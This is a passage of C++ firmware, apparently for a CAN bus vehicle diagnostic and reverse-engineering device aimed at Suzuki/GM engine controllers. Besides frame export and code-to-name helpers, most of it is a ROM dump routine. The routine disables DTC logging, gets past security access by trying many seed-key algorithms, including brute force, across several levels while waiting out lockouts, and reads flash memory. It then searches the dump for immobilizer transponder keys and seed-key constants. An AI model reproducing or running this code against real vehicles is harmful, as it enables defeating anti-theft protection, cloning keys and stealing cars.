        if (s.signal_name) r += " [" + String(s.signal_name) + "]";
        if (s.is_periodic) r += " P:" + String(s.period_ms) + "ms";
        r += "\\n";
    }
    if (discoveredModuleCount_ > 0) {
        r += "\\n## Discovered Modules\\n";
        for (uint8_t i = 0; i < discoveredModuleCount_; i++) {
            DiscoveredModule& m = discoveredModules_[i];
            r += "- " + String(m.name) + " (0x" + String(m.tx_id, HEX) + ") "
               + (m.is_swcan ? "SWCAN" : "CANHS");
            if (m.sw_version[0]) r += " SW:" + String(m.sw_version);
            r += "\\n";
        }
    }
    return r;
}

String SuzukiReverseEngineering::exportCaptureJSON(bool include_analysis) {
    JsonDocument doc;
    doc["count"] = captureCount_;
    doc["patterns"] = patternCount_;
    doc["correlations"] = correlationCount_;
    doc["ids"] = idStatsCount_;
    String result;
    serializeJson(doc, result);
    return result;
}

String SuzukiReverseEngineering::exportCaptureCSV() {
    String csv = "timestamp,id,dlc,data,bus,category,decoded\\n";
    for (uint16_t i = 0; i < captureCount_ && i < 500; i++) {
        RevEngFrame& f = capturedFrames_[i];
        csv += String(f.timestamp_ms) + ",0x" + String(f.id, HEX) + "," + String(f.dlc) + ",";
        for (uint8_t b = 0; b < f.dlc; b++) {
            char hex[4]; sprintf(hex, "%02X", f.data[b]); csv += hex;
        }
        csv += String(",") + (f.is_swcan ? "SWCAN" : "CANHS") + ","
             + categoryToString(f.category) + "," + f.decoded + "\\n";
    }
    return csv;
}

// ═══════════════════════════════════════════════════════════════════════
//  STRING HELPERS
// ═══════════════════════════════════════════════════════════════════════

const char* SuzukiReverseEngineering::nrcToString(uint8_t nrc) {
    return UDSClient::nrcToString(nrc);
}

const char* SuzukiReverseEngineering::serviceToString(uint8_t service) {
    switch (service) {
        case 0x10: return "DiagSession";
        case 0x11: return "ECUReset";
        case 0x14: return "ClearDTC";
        case 0x19: return "ReadDTC";
        case 0x22: return "ReadDID";
        case 0x23: return "ReadMemory";
        case 0x27: return "SecAccess";
        case 0x28: return "CommCtrl";
        case 0x2E: return "WriteDID";
        case 0x2F: return "IOCtrl";
        case 0x31: return "RoutineCtrl";
        case 0x34: return "RequestDL";
        case 0x35: return "RequestUL";
        case 0x36: return "TransferData";
        case 0x37: return "TransferExit";
        case 0x3D: return "WriteMemory";
        case 0x3E: return "TesterPresent";
        case 0x85: return "DTCSetting";
        default:   return "Unknown";
    }
}

const char* SuzukiReverseEngineering::didToString(uint16_t did) {
    for (uint8_t i = 0; i < KNOWN_DID_COUNT; i++) {
        if (KNOWN_DIDS[i].did == did) return KNOWN_DIDS[i].name;
    }
    return "Unknown DID";
}

const char* SuzukiReverseEngineering::categoryToString(FrameCategory cat) {
    switch (cat) {
        case CAT_UNKNOWN:              return "Unknown";
        case CAT_UDS_REQUEST:          return "UDS Request";
        case CAT_UDS_RESPONSE:         return "UDS Response";
        case CAT_UDS_NEGATIVE_RESPONSE:return "UDS NRC";
        case CAT_TDM_KEYFOB:          return "TDM KeyFob";
        case CAT_TDM_PRESENCE:         return "TDM Presence";
        case CAT_PERIODIC_HEARTBEAT:   return "Periodic";
        case CAT_STATE_CHANGE:         return "State Change";
        case CAT_SECURITY_SEED:        return "Security Seed";
        case CAT_SECURITY_KEY:         return "Security Key";
        case CAT_SESSION_CONTROL:      return "Session";
        case CAT_MEMORY_OPERATION:     return "Memory Op";
        case CAT_DTC_OPERATION:        return "DTC Op";
        case CAT_DATA_TRANSFER:        return "Data Transfer";
        case CAT_ENCRYPTED_DATA:       return "Encrypted";
        default:                       return "?";
    }
}

const char* SuzukiReverseEngineering::algoToString(SecurityAlgo algo) {
    switch (algo) {
        case ALGO_XOR_CONSTANT:        return "XOR Constant";
        case ALGO_SUZUKI_STD:          return "Suzuki Standard";
        case ALGO_GM_LEVEL1:           return "GM Level 1";
        case ALGO_GM_LEVEL3:           return "GM Level 3";
        case ALGO_ROTATE_COMPLEMENT:   return "Rotate+Complement";
        case ALGO_ARITHMETIC:          return "Arithmetic";
        case ALGO_BRUTEFORCE_2BYTE:    return "Bruteforce 2-byte";
        case ALGO_GMLAN_SPS:           return "GMLAN SPS";
        case ALGO_GMLAN_DEVCTRL:       return "GMLAN DevCtrl";
        default:                       return "Unknown";
    }
}

// ═══════════════════════════════════════════════════════════════════════
//  GMLAN STRING HELPERS
// ═══════════════════════════════════════════════════════════════════════

const char* SuzukiReverseEngineering::gmlanDidToString(uint8_t did) const {
    for (uint8_t i = 0; i < GMLAN_DID_COUNT; i++) {
        if (GMLAN_DIDS[i].did == did) return GMLAN_DIDS[i].name;
    }
    return "Unknown GMLAN DID";
}

const char* SuzukiReverseEngineering::gmlanServiceToString(uint8_t sid) {
    switch (sid) {
        case 0x04: return "ClearDiagInfo";
        case 0x10: return "InitDiagOp";
        case 0x12: return "ReadFailureRecord";
        case 0x1A: return "ReadDIDByID";
        case 0x20: return "ReturnToNormal";
        case 0x22: return "ReadDIDByAddr";
        case 0x23: return "ReadMemByAddr";
        case 0x27: return "SecurityAccess";
        case 0x28: return "DisableNormalComm";
        case 0x2C: return "DynDefDataID";
        case 0x2D: return "DefPIDByAddr";
        case 0x34: return "RequestDownload";
        case 0x36: return "TransferData";
        case 0x3B: return "WriteDIDByID";
        case 0x3E: return "TesterPresent";
        case 0xA2: return "ReportProgState";
        case 0xA5: return "ProgrammingMode";
        case 0xA9: return "ReadDiagInfo";
        case 0xAA: return "ReadByPacketId";
        case 0xAE: return "DeviceControl";
        default:   return "Unknown GMLAN";
    }
}

const char* SuzukiReverseEngineering::gmlanNrcToString(uint8_t nrc) {
    switch (nrc) {
        // Standard NRCs
        case 0x10: return "GeneralReject";
        case 0x11: return "ServiceNotSupported";
        case 0x12: return "SubFuncNotSupported";
        case 0x13: return "InvalidFormat";
        case 0x14: return "ResponseTooLong";
        case 0x21: return "BusyRepeatRequest";
        case 0x22: return "ConditionsNotCorrect";
        case 0x24: return "RequestSequenceError";
        case 0x25: return "NoResponseFromSubnet";
        case 0x31: return "RequestOutOfRange";
        case 0x33: return "SecurityAccessDenied";
        case 0x35: return "InvalidKey";
        case 0x36: return "ExceededAttempts";
        case 0x37: return "RequiredTimeNotExpired";
        case 0x72: return "GeneralProgrammingFailure";
        case 0x78: return "RequestCorrectlyReceived-ResponsePending";
        case 0x7E: return "SubFuncNotSupportedInSession";
        case 0x7F: return "ServiceNotSupportedInSession";
        // GMLAN-specific NRCs
        case GMLAN_NRC_SCHEDULER_FULL:          return "SchedulerFull";
        case GMLAN_NRC_VOLTAGE_OUT_OF_RANGE:    return "VoltageOutOfRange";
        case GMLAN_NRC_GENERAL_PROG_FAILURE:    return "GeneralProgFailure";
        case GMLAN_NRC_DEVICE_TYPE_ERROR:       return "DeviceTypeError";
        case GMLAN_NRC_READY_FOR_DL_DTC_STORED:  return "ReadyForDownload-DTCStored";
        case GMLAN_NRC_DEVICE_CTRL_LIMITS_EXCEEDED: return "DevCtrlLimitsExceeded";
        default: {
            static char buf[16];
            snprintf(buf, sizeof(buf), "NRC:0x%02X", nrc);
            return buf;
        }
    }
}

const char* SuzukiReverseEngineering::gmlanProgStateToString(uint8_t state) {
    switch (state) {
        case GMLAN_PROG_FULLY_PROGRAMMED:          return "FullyProgrammed";
        case GMLAN_PROG_NO_OP_SW_CAL:             return "NoOpSW+Cal";
        case GMLAN_PROG_OP_SW_NO_CAL:             return "OpSW-NoCal";
        case GMLAN_PROG_DEFAULT_CAL:               return "DefaultCal";
        case GMLAN_PROG_MEM_FAULT_BOOT:            return "MemFault-Boot";
        default: {
            static char buf[24];
            snprintf(buf, sizeof(buf), "ProgState:0x%02X", state);
            return buf;
        }
    }
}

// ═══════════════════════════════════════════════════════════════════════
//  ROM / FLASH EXTRACTION via UDS $23, $35/$36/$37
//  Multi-method: tries RequestUpload first (faster), falls back to
//  ReadMemoryByAddress (universal).  Saves to LittleFS.
//  Searches extracted data for immobilizer keys.
// ═══════════════════════════════════════════════════════════════════════

// GM ECM timing constants for ROM extraction
static const uint32_t ROM_P2_STAR       = 5000;   // P2* extended timeout
static const uint32_t ROM_SEC_LOCKOUT   = 11000;  // Security lockout cooldown
static const uint32_t ROM_STEP_GAP      = 100;    // Inter-step gap
static const uint32_t ROM_BLOCK_DELAY   = 50;     // Delay between TransferData blocks
static const uint16_t ROM_READMEM_CHUNK = 64;     // Bytes per $23 request (conservative)

bool SuzukiReverseEngineering::startROMExtraction(uint32_t start_addr, uint32_t length,
                                                   bool use_canhs, const char* filename) {
    if (romStep_ != ROM_IDLE) {
        lastError_ = "ROM extraction already running";
        return false;
    }
    // Limit to 256KB to protect PSRAM
    if (length > 262144) length = 262144;
    if (length == 0) { lastError_ = "Length=0"; return false; }

    // Allocate buffer in PSRAM if available
    if (romBuffer_) { free(romBuffer_); romBuffer_ = nullptr; }
    romBuffer_ = (uint8_t*)ps_malloc(length);
    if (!romBuffer_) {
        romBuffer_ = (uint8_t*)malloc(length);
    }
    if (!romBuffer_) {
        lastError_ = "Failed to allocate ROM buffer";
        return false;
    }
    memset(romBuffer_, 0xFF, length);

    romStartAddr_   = start_addr;
    romTotalSize_   = length;
    romBytesRead_   = 0;
    romUseCANHS_    = use_canhs;
    romMaxBlockLen_  = 0;
    romBlockSeq_    = 0;
    romSecurityLevel_ = 0;
    romRetryCount_  = 0;
    romSupports35_  = false;
    romSupports23_  = false;
    lastRomMs_      = 0;

    memset(&romResult_, 0, sizeof(romResult_));
    romResult_.startAddr = start_addr;
    romResult_.totalSize = length;
    snprintf(romResult_.status, sizeof(romResult_.status), "Iniciando...");

    // Generate filename
    if (filename && filename[0]) {
        snprintf(romFilename_, sizeof(romFilename_), "/rom/%s", filename);
    } else {
        snprintf(romFilename_, sizeof(romFilename_), "/rom/ecm_%06X_%uK.bin",
                 start_addr, length / 1024);
    }

    romStep_ = ROM_SESSION_EXT;
    advancedOpState_ = OP_ROM_EXTRACT;
    Serial.printf("[ROM] Extraction started: 0x%06X, %u bytes, %s → %s\n",
                  start_addr, length, use_canhs ? "CANHS" : "SWCAN", romFilename_);
    return true;
}

void SuzukiReverseEngineering::stopROMExtraction() {
    if (romStep_ == ROM_IDLE) return;
    Serial.printf("[ROM] Extraction stopped at %u/%u bytes\n", romBytesRead_, romTotalSize_);

    // Try to save whatever we got
    if (romBytesRead_ > 0) {
        romSaveToFile();
        romSearchKeys();
    }

    romStep_ = ROM_IDLE;
    advancedOpState_ = OP_IDLE;
    if (romBuffer_) { free(romBuffer_); romBuffer_ = nullptr; }
}

float SuzukiReverseEngineering::getROMExtractionProgress() const {
    if (romTotalSize_ == 0) return 0.0f;
    return (float)romBytesRead_ / (float)romTotalSize_ * 100.0f;
}

String SuzukiReverseEngineering::buildROMResultJSON() const {
    JsonDocument doc;
    doc["type"] = "rom_result";
    doc["startAddr"] = romResult_.startAddr;
    doc["totalSize"] = romResult_.totalSize;
    doc["bytesRead"] = romResult_.bytesRead;
    doc["method"] = romResult_.method;
    doc["savedToFile"] = romResult_.savedToFile;
    doc["keysFound"] = romResult_.keysFound;
    doc["filename"] = romResult_.filename;
    doc["status"] = romResult_.status;
    doc["progress"] = getROMExtractionProgress();

    if (romResult_.keyCount > 0) {
        JsonArray keys = doc["keyOffsets"].to<JsonArray>();
        for (uint8_t i = 0; i < romResult_.keyCount; i++) {
            char hex[12];
            snprintf(hex, sizeof(hex), "0x%06X", romResult_.keyOffsets[i]);
            keys.add(hex);
        }
    }

    String out;
    serializeJson(doc, out);
    return out;
}

void SuzukiReverseEngineering::updateROMExtraction() {
    uint32_t now = millis();
    if (now - lastRomMs_ < ROM_STEP_GAP) return;
    lastRomMs_ = now;
    feedWatchdog();

    UDSClient* uds = selectUDS(romUseCANHS_);
    if (!uds) {
        snprintf(romResult_.status, sizeof(romResult_.status), "ERROR: No UDS disponible");
        romStep_ = ROM_FAIL;
        return;
    }
    configureUDS(uds, romUseCANHS_ ? 0x7E0 : 0x7E0, romUseCANHS_ ? 0x7E8 : 0x7E8, ROM_P2_STAR);

    switch (romStep_) {

    case ROM_SESSION_EXT: {
        Serial.println("[ROM] Step 1: ExtendedDiagSession...");
        snprintf(romResult_.status, sizeof(romResult_.status), "Sesión extendida...");
        if (uds->diagnosticSessionControl(UDS_SESSION_EXTENDED)) {
            Serial.println("[ROM]  → ExtSession OK");
            romStep_ = ROM_DISABLE_DTC;
        } else {
            Serial.printf("[ROM]  → ExtSession FAIL NRC 0x%02X, retrying...\n", uds->getLastNRC());
            if (++romRetryCount_ > 3) {
                // Try progSession directly
                romStep_ = ROM_SESSION_PROG;
                romRetryCount_ = 0;
            }
        }
        break;
    }

    case ROM_DISABLE_DTC: {
        Serial.println("[ROM] Step 2: DisableDTC...");
        uds->controlDTCSetting(0x02); // Best effort
        delay(ROM_STEP_GAP);
        romStep_ = ROM_SESSION_PROG;
        romRetryCount_ = 0;
        break;
    }

    case ROM_SESSION_PROG: {
        Serial.println("[ROM] Step 3: ProgSession...");
        snprintf(romResult_.status, sizeof(romResult_.status), "Sesión programación...");
        if (uds->diagnosticSessionControl(UDS_SESSION_PROGRAMMING)) {
            Serial.println("[ROM]  → ProgSession OK");
            romStep_ = ROM_SECURITY_UNLOCK;
            romRetryCount_ = 0;
        } else {
            uint8_t nrc = uds->getLastNRC();
            Serial.printf("[ROM]  → ProgSession FAIL NRC 0x%02X\n", nrc);
            if (nrc == 0x78) {
                delay(ROM_P2_STAR); // ResponsePending
            } else if (++romRetryCount_ > 3) {
                // Try without programming session (some ECUs allow read in Extended)
                Serial.println("[ROM]  → Skipping ProgSession, trying ExtSession reads...");
                romStep_ = ROM_PROBE_METHODS;
                romRetryCount_ = 0;
            }
        }
        break;
    }

    case ROM_SECURITY_UNLOCK: {
        Serial.println("[ROM] Step 4: SecurityAccess...");
        snprintf(romResult_.status, sizeof(romResult_.status), "Desbloqueo seguridad...");
        if (romUnlockSecurity()) {
            Serial.printf("[ROM]  → Security OK (level 0x%02X)\n", romSecurityLevel_);
            romStep_ = ROM_PROBE_METHODS;
            romRetryCount_ = 0;
        } else {
            Serial.println("[ROM]  → Security FAIL (continuing anyway — some ECUs allow read without unlock)");
            romStep_ = ROM_PROBE_METHODS;
            romRetryCount_ = 0;
        }
        break;
    }

    case ROM_PROBE_METHODS: {
        Serial.println("[ROM] Step 5: Probing extraction methods...");
        snprintf(romResult_.status, sizeof(romResult_.status), "Probando métodos...");

        // Probe $35 RequestUpload
        uint16_t maxBlock = 0;
        romSupports35_ = uds->requestUpload(romStartAddr_, romTotalSize_, &maxBlock, 4, 4);
        if (romSupports35_) {
            romMaxBlockLen_ = maxBlock;
            if (romMaxBlockLen_ < 4) romMaxBlockLen_ = 64;
            if (romMaxBlockLen_ > 253) romMaxBlockLen_ = 253;
            Serial.printf("[ROM]  → $35 RequestUpload OK! maxBlock=%u\n", romMaxBlockLen_);
            // RequestUpload was accepted, go to TransferData
            romBlockSeq_ = 1;
            romStep_ = ROM_TRANSFER_DATA;
            romResult_.method = 0x35;
            break;
        }
        Serial.printf("[ROM]  → $35 not supported (NRC 0x%02X)\n", uds->getLastNRC());

        // Probe $23 ReadMemoryByAddress with small test read
        uint8_t testBuf[16];
        uint16_t testLen = 16;
        romSupports23_ = uds->readMemoryByAddress(romStartAddr_, 16, testBuf, &testLen, 4, 2);
        if (!romSupports23_) {
            romSupports23_ = uds->readMemoryByAddress(romStartAddr_, 16, testBuf, &testLen, 3, 2);
        }
        if (romSupports23_) {
            Serial.printf("[ROM]  → $23 ReadMemory OK! (%u bytes test)\n", testLen);
            romStep_ = ROM_READMEM_LOOP;
            romResult_.method = 0x23;
            break;
        }
        Serial.printf("[ROM]  → $23 not supported either (NRC 0x%02X)\n", uds->getLastNRC());

        // Neither method works
        snprintf(romResult_.status, sizeof(romResult_.status),
                 "ERROR: Ni $35 ni $23 soportados");
        romStep_ = ROM_FAIL;
        break;
    }

    case ROM_TRANSFER_DATA: {
        // $36 TransferData — block loop
        if (romBytesRead_ >= romTotalSize_) {
            romStep_ = ROM_TRANSFER_EXIT;
            break;
        }

        uint16_t remaining = romTotalSize_ - romBytesRead_;
        uint16_t blockSize = (remaining < romMaxBlockLen_) ? remaining : romMaxBlockLen_;

        uint8_t outBuf[256];
        uint16_t outLen = sizeof(outBuf);

        if (uds->transferData(romBlockSeq_, nullptr, 0, outBuf, &outLen)) {
            if (outLen > 0 && romBytesRead_ + outLen <= romTotalSize_) {
                memcpy(&romBuffer_[romBytesRead_], outBuf, outLen);
                romBytesRead_ += outLen;
                romResult_.bytesRead = romBytesRead_;
            }
            romBlockSeq_++;
            if (romBlockSeq_ == 0) romBlockSeq_ = 1; // Wrap 255→1

            // Progress log every 4KB
            if (romBytesRead_ % 4096 < blockSize) {
                Serial.printf("[ROM] $36 progress: %u/%u (%.1f%%)\n",
                              romBytesRead_, romTotalSize_, getROMExtractionProgress());
                snprintf(romResult_.status, sizeof(romResult_.status),
                         "$36 Upload: %u/%u bytes (%.0f%%)",
                         romBytesRead_, romTotalSize_, getROMExtractionProgress());
            }
            // Send TesterPresent every 8 blocks
            if ((romBlockSeq_ % 8) == 0) {
                uds->testerPresent(true);
            }
            romRetryCount_ = 0;
        } else {
            uint8_t nrc = uds->getLastNRC();
            Serial.printf("[ROM] $36 block %u FAIL NRC 0x%02X\n", romBlockSeq_, nrc);
            if (nrc == 0x78) {
                delay(ROM_P2_STAR);
                // Don't increment retry, just wait
            } else if (nrc == 0x24 || nrc == 0x71) {
                // Wrong block sequence or transfer abort — try exit and fallback
                uds->requestTransferExit();
                Serial.println("[ROM]  → Transfer aborted, falling back to $23...");
                romStep_ = ROM_READMEM_LOOP;
                romRetryCount_ = 0;
                break;
            } else if (++romRetryCount_ > 5) {
                // Save what we have and fallback
                Serial.printf("[ROM]  → Too many errors at offset %u, trying $23 fallback\n", romBytesRead_);
                uds->requestTransferExit();
                romStep_ = ROM_READMEM_LOOP;
                romRetryCount_ = 0;
                break;
            }
        }
        feedWatchdog();
        delay(ROM_BLOCK_DELAY);
        break;
    }

    case ROM_TRANSFER_EXIT: {
        Serial.println("[ROM] Step: TransferExit...");
        uds->requestTransferExit(); // Best effort
        romStep_ = ROM_SAVE_FILE;
        break;
    }

    case ROM_READMEM_LOOP: {
        // $23 ReadMemoryByAddress — chunk by chunk
        if (romBytesRead_ >= romTotalSize_) {
            romStep_ = ROM_SAVE_FILE;
            break;
        }

        uint32_t addr = romStartAddr_ + romBytesRead_;
        uint16_t remaining = romTotalSize_ - romBytesRead_;
        uint16_t chunkSize = (remaining < ROM_READMEM_CHUNK) ? remaining : ROM_READMEM_CHUNK;
        uint16_t dataLen = chunkSize;

        // Try 4-byte addressing first, then 3-byte
        bool ok = uds->readMemoryByAddress(addr, chunkSize,
                                            &romBuffer_[romBytesRead_], &dataLen, 4, 2);
        if (!ok) {
            ok = uds->readMemoryByAddress(addr, chunkSize,
                                           &romBuffer_[romBytesRead_], &dataLen, 3, 2);
        }

        if (ok && dataLen > 0) {
            romBytesRead_ += dataLen;
            romResult_.bytesRead = romBytesRead_;
            romResult_.method = 0x23;
            romRetryCount_ = 0;

            // Progress every 4KB
            if (romBytesRead_ % 4096 < chunkSize) {
                Serial.printf("[ROM] $23 progress: %u/%u (%.1f%%)\n",
                              romBytesRead_, romTotalSize_, getROMExtractionProgress());
                snprintf(romResult_.status, sizeof(romResult_.status),
                         "$23 ReadMem: %u/%u bytes (%.0f%%)",
                         romBytesRead_, romTotalSize_, getROMExtractionProgress());
            }
            // TesterPresent every 64 reads
            if ((romBytesRead_ / chunkSize) % 64 == 0) {
                uds->testerPresent(true);
            }
        } else {
            uint8_t nrc = uds->getLastNRC();
            if (nrc == 0x78) {
                delay(ROM_P2_STAR);
            } else if (nrc == 0x33 || nrc == 0x35) {
                // Security denied — try re-unlock
                Serial.println("[ROM] $23 security denied, attempting re-unlock...");
                if (romUnlockSecurity()) {
                    Serial.println("[ROM]  → Re-unlock OK, continuing...");
                } else {
                    Serial.println("[ROM]  → Re-unlock FAIL, saving partial dump...");
                    romStep_ = ROM_SAVE_FILE;
                    break;
                }
            } else if (nrc == 0x31) {
                // Out of range — skip this chunk
                Serial.printf("[ROM] $23 addr 0x%06X out of range, skipping...\n", addr);
                romBytesRead_ += chunkSize; // Fill with 0xFF (already done)
                romRetryCount_ = 0;
            } else if (++romRetryCount_ > 10) {
                Serial.printf("[ROM] $23 too many errors, saving partial (%u bytes)...\n", romBytesRead_);
                romStep_ = ROM_SAVE_FILE;
                break;
            } else {
                delay(200); // Small backoff
            }
        }
        feedWatchdog();
        break;
    }

    case ROM_SAVE_FILE: {
        Serial.printf("[ROM] Step: Saving %u bytes to %s...\n", romBytesRead_, romFilename_);
        snprintf(romResult_.status, sizeof(romResult_.status), "Guardando %u bytes...", romBytesRead_);
        romSaveToFile();
        romStep_ = ROM_SEARCH_KEYS;
        break;
    }

    case ROM_SEARCH_KEYS: {
        Serial.println("[ROM] Step: Searching for immobilizer keys...");
        snprintf(romResult_.status, sizeof(romResult_.status), "Buscando claves...");
        romSearchKeys();
        romStep_ = ROM_CLEANUP;
        break;
    }

    case ROM_CLEANUP: {
        Serial.println("[ROM] Step: Cleanup...");
        // Return to default session
        uds->diagnosticSessionControl(UDS_SESSION_DEFAULT);
        delay(100);
        uds->controlDTCSetting(0x01); // Re-enable DTC

        snprintf(romResult_.status, sizeof(romResult_.status),
                 "Completo: %u bytes, método $%02X%s%s",
                 romBytesRead_, romResult_.method,
                 romResult_.savedToFile ? ", guardado" : "",
                 romResult_.keysFound ? ", CLAVES ENCONTRADAS!" : "");
        romResult_.bytesRead = romBytesRead_;

        Serial.printf("[ROM] ✅ Extraction complete: %u bytes via $%02X\n",
                      romBytesRead_, romResult_.method);
        if (romResult_.keysFound) {
            Serial.printf("[ROM] 🔑 Found %u potential key locations!\n", romResult_.keyCount);
        }

        romStep_ = ROM_DONE;
        advancedOpState_ = OP_COMPLETE;
        if (romBuffer_) { free(romBuffer_); romBuffer_ = nullptr; }
        break;
    }

    case ROM_FAIL: {
        Serial.printf("[ROM] ❌ Extraction failed: %s\n", romResult_.status);
        advancedOpState_ = OP_ERROR;
        romStep_ = ROM_IDLE;
        if (romBuffer_) { free(romBuffer_); romBuffer_ = nullptr; }
        break;
    }

    default:
        break;
    }
}

// ── Security unlock for ROM extraction ─────────────────────────────────
bool SuzukiReverseEngineering::romUnlockSecurity() {
    UDSClient* uds = selectUDS(romUseCANHS_);
    if (!uds) return false;

    // Try known GM security levels: 0x01, 0x03, 0x11, 0x61
    static const uint8_t levels[] = { 0x01, 0x03, 0x11, 0x61 };

    for (uint8_t li = 0; li < 4; li++) {
        uint8_t level = levels[li];
        uint8_t seed[8] = {};
        uint8_t seedLen = 0;

        Serial.printf("[ROM-SEC] Trying level 0x%02X...\n", level);

        if (!uds->requestSeed(level, seed, &seedLen)) {
            uint8_t nrc = uds->getLastNRC();
            if (nrc == 0x36) {
                Serial.printf("[ROM-SEC]  Level 0x%02X: exceeded attempts, cooldown %ums\n",
                              level, ROM_SEC_LOCKOUT);
                delay(ROM_SEC_LOCKOUT);
                feedWatchdog();
                continue;
            }
            if (nrc == 0x12 || nrc == 0x11) continue; // Not supported
            continue;
        }

        // Zero seed = already unlocked
        bool allZero = true;
        for (uint8_t i = 0; i < seedLen; i++) { if (seed[i]) { allZero = false; break; } }
        if (allZero) {
            Serial.printf("[ROM-SEC]  Level 0x%02X: already unlocked!\n", level);
            romSecurityLevel_ = level;
            return true;
        }

        // Try known algorithm first, then brute-force short keys
        if (securityState_.algorithm_known) {
            if (trySeedToKeyAlgorithm(uds, level, securityState_.working_algo)) {
                romSecurityLevel_ = level;
                Serial.printf("[ROM-SEC]  Level 0x%02X: unlock OK with known algo\n", level);
                return true;
            }
        }

        // Try all algorithms
        for (uint8_t a = 0; a < ALGO_COUNT; a++) {
            SecurityAlgo algo = (SecurityAlgo)a;
            if (trySeedToKeyAlgorithm(uds, level, algo)) {
                romSecurityLevel_ = level;
                securityState_.algorithm_known = true;
                securityState_.working_algo = algo;
                Serial.printf("[ROM-SEC]  Level 0x%02X: unlock OK with algo %s\n",
                              level, algoToString(algo));
                return true;
            }
            // Re-request seed after failed key (some ECUs invalidate seed)
            uds->requestSeed(level, seed, &seedLen);
            feedWatchdog();
        }

        Serial.printf("[ROM-SEC]  Level 0x%02X: all algos failed\n", level);
        delay(ROM_SEC_LOCKOUT);
        feedWatchdog();
    }
    return false;
}

// ── Save ROM buffer to LittleFS ────────────────────────────────────────
bool SuzukiReverseEngineering::romSaveToFile() {
    if (!romBuffer_ || romBytesRead_ == 0) {
        romResult_.savedToFile = false;
        return false;
    }

    // Ensure /rom directory exists
    if (!LittleFS.exists("/rom")) {
        LittleFS.mkdir("/rom");
    }

    File f = LittleFS.open(romFilename_, "w");
    if (!f) {
        Serial.printf("[ROM] Failed to open %s for writing\n", romFilename_);
        romResult_.savedToFile = false;
        return false;
    }

    size_t written = f.write(romBuffer_, romBytesRead_);
    f.close();

    if (written == romBytesRead_) {
        Serial.printf("[ROM] Saved %u bytes to %s\n", romBytesRead_, romFilename_);
        romResult_.savedToFile = true;
        strncpy(romResult_.filename, romFilename_, sizeof(romResult_.filename) - 1);
        return true;
    }

    Serial.printf("[ROM] Write incomplete: %u/%u bytes\n", (uint32_t)written, romBytesRead_);
    romResult_.savedToFile = false;
    return false;
}

// ── Search for immobilizer keys in ROM dump ─────────────────────────────
// GM PK3+ uses 40-bit transponder keys stored at specific regions.
// Common patterns: key data near 0xFFF0xx, surrounded by specific headers,
// or as 5-byte sequences following known markers.
void SuzukiReverseEngineering::romSearchKeys() {
    if (!romBuffer_ || romBytesRead_ < 32) {
        romResult_.keysFound = false;
        return;
    }

    romResult_.keyCount = 0;

    // Pattern 1: GM PK3+ key storage markers
    // Keys are often stored as: [marker_byte] [5 bytes key data] [checksum]
    // Common markers: 0xA5, 0x5A, 0xAA, 0x55 followed by non-FF non-00 5-byte sequences
    static const uint8_t markers[] = { 0xA5, 0x5A, 0xAA, 0x55 };

    for (uint32_t i = 0; i < romBytesRead_ - 8 && romResult_.keyCount < 8; i++) {
        for (uint8_t m = 0; m < sizeof(markers); m++) {
            if (romBuffer_[i] != markers[m]) continue;

            // Check if next 5 bytes look like a key (not all-FF, not all-00, has entropy)
            uint8_t* candidate = &romBuffer_[i + 1];
            bool allFF = true, all00 = true;
            uint8_t uniqueBytes = 0;
            uint8_t seen[256] = {};
            for (uint8_t k = 0; k < 5; k++) {
                if (candidate[k] != 0xFF) allFF = false;
                if (candidate[k] != 0x00) all00 = false;
                if (!seen[candidate[k]]) { seen[candidate[k]] = 1; uniqueBytes++; }
            }

            if (!allFF && !all00 && uniqueBytes >= 3) {
                uint32_t absAddr = romStartAddr_ + i;
                Serial.printf("[ROM-KEY] Potential key at offset 0x%06X (abs 0x%06X): "
                              "%02X %02X %02X %02X %02X\n",
                              i, absAddr,
                              candidate[0], candidate[1], candidate[2],
                              candidate[3], candidate[4]);
                romResult_.keyOffsets[romResult_.keyCount++] = absAddr;
                i += 6; // Skip past this match
                break;
            }
        }
    }

    // Pattern 2: VTD (Vehicle Theft Deterrent) data block
    // Look for sequences of 8+ bytes that look like encrypted transponder IDs
    // typically stored in a block with specific alignment
    for (uint32_t i = 0; i < romBytesRead_ - 32 && romResult_.keyCount < 8; i += 16) {
        // Check for a "key table" — multiple 8-byte entries that aren't erased
        uint8_t nonTrivialEntries = 0;
        for (uint8_t e = 0; e < 4; e++) {
            uint8_t* entry = &romBuffer_[i + e * 8];
            bool trivial = true;
            for (uint8_t b = 0; b < 8; b++) {
                if (entry[b] != 0xFF && entry[b] != 0x00) { trivial = false; break; }
            }
            if (!trivial) nonTrivialEntries++;
        }

        if (nonTrivialEntries >= 3) {
            // Looks like a populated key table
            uint32_t absAddr = romStartAddr_ + i;
            bool alreadyFound = false;
            for (uint8_t k = 0; k < romResult_.keyCount; k++) {
                if (abs((int32_t)(romResult_.keyOffsets[k] - absAddr)) < 64) {
                    alreadyFound = true; break;
                }
            }
            if (!alreadyFound) {
                Serial.printf("[ROM-KEY] Potential key table at 0x%06X (abs 0x%06X)\n", i, absAddr);
                romResult_.keyOffsets[romResult_.keyCount++] = absAddr;
            }
        }
    }

    // Pattern 3: Seed-Key algorithm constants
    // GM ECMs often store the seed→key transformation constants near the algorithm code
    // Look for known magic values: 0xC541, 0xA946, 0x7856 (common GM seed-key consts)
    static const uint16_t magicVals[] = { 0xC541, 0xA946, 0x7856, 0x3412, 0xAAAA };
    for (uint32_t i = 0; i < romBytesRead_ - 4 && romResult_.keyCount < 8; i += 2) {
        uint16_t val = (romBuffer_[i] << 8) | romBuffer_[i + 1];
        for (uint8_t m = 0; m < sizeof(magicVals) / sizeof(magicVals[0]); m++) {
            if (val == magicVals[m]) {
                uint32_t absAddr = romStartAddr_ + i;
                bool alreadyFound = false;
                for (uint8_t k = 0; k < romResult_.keyCount; k++) {
                    if (abs((int32_t)(romResult_.keyOffsets[k] - absAddr)) < 32) {
                        alreadyFound = true; break;
                    }
                }
                if (!alreadyFound) {
                    Serial.printf("[ROM-KEY] Seed-key constant 0x%04X at 0x%06X\n", val, absAddr);
                    romResult_.keyOffsets[romResult_.keyCount++] = absAddr;
                }
                break;
            }
        }
    }

    romResult_.keysFound = (romResult_.keyCount > 0);
    Serial.printf("[ROM-KEY] Search complete: %u potential locations found\n", romResult_.keyCount);
}
